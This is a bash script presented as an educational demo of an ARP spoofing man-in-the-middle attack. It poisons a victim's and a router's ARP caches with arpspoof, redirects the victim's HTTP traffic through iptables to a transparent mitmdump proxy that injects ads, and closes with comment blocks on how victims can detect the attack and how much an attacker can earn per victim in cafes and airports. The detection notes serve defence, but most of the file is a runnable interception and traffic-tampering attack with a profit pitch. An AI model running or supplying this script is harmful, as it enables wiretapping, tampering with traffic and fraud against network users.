#!/bin/bash
# ARP SPOOFING ATTACK - Example Attack Script
# ============================================
#
# ⚠️  LEGAL WARNING: This is for EDUCATIONAL PURPOSES ONLY
#     ARP spoofing is ILLEGAL - wiretapping and computer fraud
#     Use only for understanding how attacks work
#
# This demonstrates Man-in-the-Middle attack on local network

echo "=========================================="
echo "ARP SPOOFING MitM ATTACK - Educational Demo"
echo "=========================================="
echo ""
echo "⚠️  WARNING: This is ILLEGAL to use on others' networks!"
echo "For educational purposes only!"
echo ""

# ============================================================================
# ATTACK OVERVIEW
# ============================================================================
# 
# Normal network flow:
# Victim PC (192.168.1.100) → Router (192.168.1.1) → Internet
#
# After ARP spoofing:
# Victim PC → Attacker (pretending to be router) → Router → Internet
#                ↓
#         Inject ads here!
#
# ============================================================================

# Configuration
INTERFACE="wlan0"              # Attacker's network interface
VICTIM_IP="192.168.1.100"      # Target victim IP
ROUTER_IP="192.168.1.1"        # Router/gateway IP
PROXY_PORT="8080"              # Port for injection proxy

# ============================================================================
# STEP 1: Enable IP Forwarding (become a router)
# ============================================================================
echo "[STEP 1] Enabling IP forwarding..."
echo 1 > /proc/sys/net/ipv4/ip_forward
echo "✓ IP forwarding enabled - traffic will flow through us"
echo ""

# ============================================================================
# STEP 2: Start ARP Spoofing
# ============================================================================
echo "[STEP 2] Starting ARP spoofing..."
echo "This tells the victim that WE are the router"
echo "And tells the router that WE are the victim"
echo ""

# Tell victim: "I am the router"
arpspoof -i $INTERFACE -t $VICTIM_IP $ROUTER_IP &
ARPSPOOF_PID1=$!

# Tell router: "I am the victim"  
arpspoof -i $INTERFACE -t $ROUTER_IP $VICTIM_IP &
ARPSPOOF_PID2=$!

echo "✓ ARP spoofing started"
echo "  - Victim thinks we are the router"
echo "  - Router thinks we are the victim"
echo "  - All victim's traffic now flows through US!"
echo ""

sleep 2

# ============================================================================
# STEP 3: Redirect HTTP traffic to injection proxy
# ============================================================================
echo "[STEP 3] Redirecting HTTP traffic to injection proxy..."

# Redirect victim's HTTP traffic (port 80) to our proxy (port 8080)
iptables -t nat -A PREROUTING -p tcp --source $VICTIM_IP --dport 80 \
         -j REDIRECT --to-port $PROXY_PORT

echo "✓ HTTP traffic redirected to injection proxy on port $PROXY_PORT"
echo ""

# ============================================================================
# STEP 4: Start injection proxy (using mitmproxy)
# ============================================================================
echo "[STEP 4] Starting ad injection proxy..."
echo "This modifies HTTP responses to inject ads"
echo ""

# Start mitmproxy with injection script
mitmdump -s ad_injection_proxy.py \
         --mode transparent \
         --listen-port $PROXY_PORT \
         --showhost &
PROXY_PID=$!

echo "✓ Injection proxy started on port $PROXY_PORT"
echo ""

# ============================================================================
# ATTACK IS RUNNING
# ============================================================================
echo "=========================================="
echo "ATTACK IS ACTIVE!"
echo "=========================================="
echo ""
echo "What's happening:"
echo "  1. Victim's traffic is intercepted"
echo "  2. HTTP responses are modified"
echo "  3. Ads are injected"
echo "  4. Attacker earns money"
echo ""
echo "Victim sees:"
echo "  - Extra ads on every website"
echo "  - Pop-ups and pop-unders"
echo "  - Slower browsing"
echo "  - Their browsing is being tracked"
echo ""
echo "Attacker earns:"
echo "  - \$3-5 per 1000 ad views"
echo "  - \$5-10 per 1000 pop-ups"
echo "  - 1-10% affiliate commissions"
echo "  - \$0.10-1.00 per user for data"
echo ""
echo "Press Ctrl+C to stop the attack"
echo ""

# ============================================================================
# Wait for user to stop
# ============================================================================
trap cleanup INT

cleanup() {
    echo ""
    echo "[STOPPING] Cleaning up..."
    
    # Kill ARP spoofing
    kill $ARPSPOOF_PID1 2>/dev/null
    kill $ARPSPOOF_PID2 2>/dev/null
    
    # Kill proxy
    kill $PROXY_PID 2>/dev/null
    
    # Remove iptables rule
    iptables -t nat -D PREROUTING -p tcp --source $VICTIM_IP --dport 80 \
             -j REDIRECT --to-port $PROXY_PORT 2>/dev/null
    
    # Disable IP forwarding
    echo 0 > /proc/sys/net/ipv4/ip_forward
    
    echo "✓ Attack stopped"
    echo "✓ Network returned to normal"
    exit 0
}

# Keep running
while true; do
    sleep 1
done


# ============================================================================
# HOW VICTIMS CAN DETECT THIS ATTACK
# ============================================================================
#
# Detection Method 1: Check ARP table
# ------------------------------------
# $ arp -a
# 
# If you see the SAME MAC address for multiple IPs:
# ? (192.168.1.1) at aa:bb:cc:dd:ee:ff [ether] on wlan0
# ? (192.168.1.50) at aa:bb:cc:dd:ee:ff [ether] on wlan0  ← SAME MAC!
# 
# This is ARP spoofing!
#
#
# Detection Method 2: Use ARP monitoring tool
# --------------------------------------------
# $ arpwatch
# $ arp-scan --interface=wlan0 --localnet
#
# These tools will alert you if MAC addresses change
#
#
# Detection Method 3: Install XArp or similar
# -------------------------------------------
# XArp (Windows/Mac) monitors ARP and alerts on spoofing
#
#
# Detection Method 4: Check for duplicate IPs
# -------------------------------------------
# $ ip neigh show
#
# Look for warnings about duplicate MAC addresses
#
# ============================================================================


# ============================================================================
# WHAT ATTACKERS EARN FROM THIS
# ============================================================================
#
# Single victim scenario:
# - 100 HTTP page loads per day
# - 10 ads injected per page = 1,000 ads/day
# - $3 per 1,000 ads = $3/day
# - Plus pop-ups: 10/day × $0.01 = $0.10/day
# - Plus affiliate: ~$1/day average
# - Plus data selling: $0.03/day
#
# Total per victim: ~$4/day = $120/month
#
# 10 victims in coffee shop: $1,200/month
# 50 victims in neighborhood: $6,000/month = $72,000/year
#
# This is why public WiFi is so dangerous!
# Attackers set up in cafes, airports, hotels
# and make money from everyone who connects
#
# ============================================================================
